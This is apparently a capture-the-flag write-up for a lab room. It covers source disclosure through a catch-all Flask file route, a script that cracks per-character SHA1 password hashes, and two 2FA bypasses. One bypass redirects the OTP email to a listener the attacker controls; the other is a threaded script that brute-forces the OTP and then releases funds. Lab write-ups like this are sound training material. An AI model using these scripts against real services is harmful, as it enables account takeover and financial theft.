BreachBlocker Unlocker – Writeup

Overview
This room presents a Linux host running a Flask-based mobile portal on port 8443, alongside SSH and SMTP. The objective is to enumerate the web application, recover source code and databases, crack a user password, bypass two-factor authentication on a banking app, and retrieve three flags. The room is classified as Red Team / Hard.

Enumeration
A full TCP port scan was performed:
nmap -p- --min-rate 1000 -T4 <TARGET_IP> -oN nmap_all.txt
Open ports: 22/tcp SSH, 25/tcp SMTP, 8443/tcp HTTPS. A detailed service scan followed:
nmap -sC -sV -p22,25,8443 <TARGET_IP> -oN nmap_detail.txt
The web service on 8443 is an nginx reverse proxy serving a Flask application titled "Mobile Portal". The SMTP service is Postfix. SSH is OpenSSH on Ubuntu.

Source Code Disclosure
The Flask application defines a catch-all route:
@app.route('/<path:path>')
def serve_static(path):
    return send_from_directory('.', path)
This allows any file in the application's working directory to be downloaded. The backend and frontend code were retrieved:
curl -k https://<TARGET_IP>:8443/main.py -o main.py
curl -k https://<TARGET_IP>:8443/main.js -o main.js
Inspection of main.py revealed a comment containing the first flag (CODE_FLAG). The file also disclosed the paths to two SQLite databases: /hopflix-874297.db and /hopsecbank-12312497.db.

Hopflix Database and Password Cracking
The Hopflix database was downloaded via the catch-all route:
curl -k https://<TARGET_IP>:8443//hopflix-874297.db -o hopflix.db
The database contained a users table with an email address and a 480-character hex password_hash. The application's hopper_hash function hashes each character individually with SHA1, repeated many times. Although the source code shows a loop of 5000 iterations, the data in the database was generated with 1000 iterations. This mismatch is the key to cracking the password.
A Python script was written to brute-force each 40-character block independently:
import hashlib, string
hash_str = open('hopflix_hash.txt').read().strip()
def hopper_hash(ch, iterations):
    res = ch
    for _ in range(iterations):
        res = hashlib.sha1(res.encode()).hexdigest()
    return res
charset = string.ascii_letters + string.digits + string.punctuation + ' '
for iterations in (1000, 5000):
    password = ''
    ok = True
    for i in range(0, len(hash_str), 40):
        block = hash_str[i:i+40]
        found = None
        for c in charset:
            if hopper_hash(c, iterations) == block:
                found = c
                break
        if found is None:
            ok = False
            break
        password += found
    if ok:
        print(f"[+] Password with {iterations} iterations: {password}")
        break
The script successfully recovered the password with 1000 iterations.

Hopflix Flag
The recovered credentials were used to log into the Hopflix API:
curl -k -c cookies.txt -X POST https://<TARGET_IP>:8443/api/check-credentials \
  -H "Content-Type: application/json" \
  -d '{"email":"sbreachblocker@easterbunnies.thm","password":"<CRACKED_PASSWORD>"}'
curl -k -b cookies.txt https://<TARGET_IP>:8443/api/get-last-viewed
The response contained the second flag (HOPFLIX_FLAG).

Bank Login and 2FA Bypass
The banking app uses the same email and password. Login was performed:
curl -k -c bank_cookies.txt -X POST https://<TARGET_IP>:8443/api/bank-login \
  -H "Content-Type: application/json" \
  -d '{"account_id":"sbreachblocker@easterbunnies.thm","pin":"<CRACKED_PASSWORD>"}'
The server responded with requires_2fa: true and a list of trusted emails. Two methods were used to bypass 2FA.

Method 1 – Domain Confusion
The validate_email function checks the domain after the last @. By supplying an address like:
{"otp_email":"carrotbane@[YOUR_TUN0_IP](@easterbunnies.thm"}
the validation passes because the domain appears to be easterbunnies.thm. However, smtplib interprets [YOUR_TUN0_IP] as an IP literal and delivers the OTP to the attacker's machine. A local SMTP listener was started:
sudo python3 -m aiosmtpd -n -l 0.0.0.0:25
The 2FA request was sent, and the OTP was captured from the listener:
curl -k -b bank_cookies.txt -c bank_cookies.txt -X POST https://<TARGET_IP>:8443/api/send-2fa \
  -H "Content-Type: application/json" \
  -d '{"otp_email":"carrotbane@[YOUR_TUN0_IP](@easterbunnies.thm"}'
The captured OTP was then verified:
curl -k -b bank_cookies.txt -c bank_cookies.txt -X POST https://<TARGET_IP>:8443/api/verify-2fa \
  -H "Content-Type: application/json" \
  -d '{"code":"<OTP>"}'

Method 2 – Session Brute-Force
As a fallback, the 6-digit OTP was brute-forced. The Flask session is signed but not encrypted, so the bank_2fa_code can be decoded (though not decrypted without the AES key). Because the server deletes the code from the session after a failed attempt but the client-side cookie remains unchanged, the same encrypted OTP can be tested repeatedly. The session was decoded with flask-unsign:
flask-unsign --decode --cookie "$(grep session bank_cookies.txt | awk '{print $7}')"
A brute-force script was used with 80 concurrent threads:
import requests, concurrent.futures, sys
requests.packages.urllib3.disable_warnings()
URL_VERIFY = "https://<TARGET_IP>:8443/api/verify-2fa"
URL_RELEASE = "https://<TARGET_IP>:8443/api/release-funds"
SESSION = "<SESSION_COOKIE_VALUE>"
cookies = {"session": SESSION}
def check_chunk(start):
    for i in range(start, min(start + 1000, 1000000)):
        code = f"{i:06d}"
        try:
            r = requests.post(URL_VERIFY, json={"code": code},
                              cookies=cookies, verify=False, timeout=10)
            if r.status_code == 200 and r.json().get("success"):
                new_session = r.cookies.get("session")
                return code, new_session
        except Exception:
            pass
    return None
def main():
    with concurrent.futures.ThreadPoolExecutor(max_workers=80) as ex:
        futures = [ex.submit(check_chunk, s) for s in range(0, 1000000, 1000)]
        for f in concurrent.futures.as_completed(futures):
            res = f.result()
            if res:
                code, new_session = res
                print(f"[+] OTP found: {code}")
                r2 = requests.post(URL_RELEASE, cookies={"session": new_session}, verify=False)
                print("[+] release-funds response:")
                print(r2.text)
                sys.exit(0)
    print("[-] Code not found.")
if __name__ == "__main__":
    main()
The script found the correct OTP and automatically requested the funds.

Bank Flag
After successful 2FA verification, the release endpoint was called:
curl -k -b bank_cookies.txt -X POST https://<TARGET_IP>:8443/api/release-funds
The response contained the third flag (BANK_FLAG).

Summary
The room demonstrated several vulnerabilities: a catch-all file-serving route that exposed source code and databases; a mismatch between the stated and actual hash iteration count; per-character password hashing that enabled efficient brute-force; domain confusion in email validation that allowed OTP interception; and a replayable session that permitted brute-forcing the 2FA code. All three flags were retrieved by chaining these weaknesses.
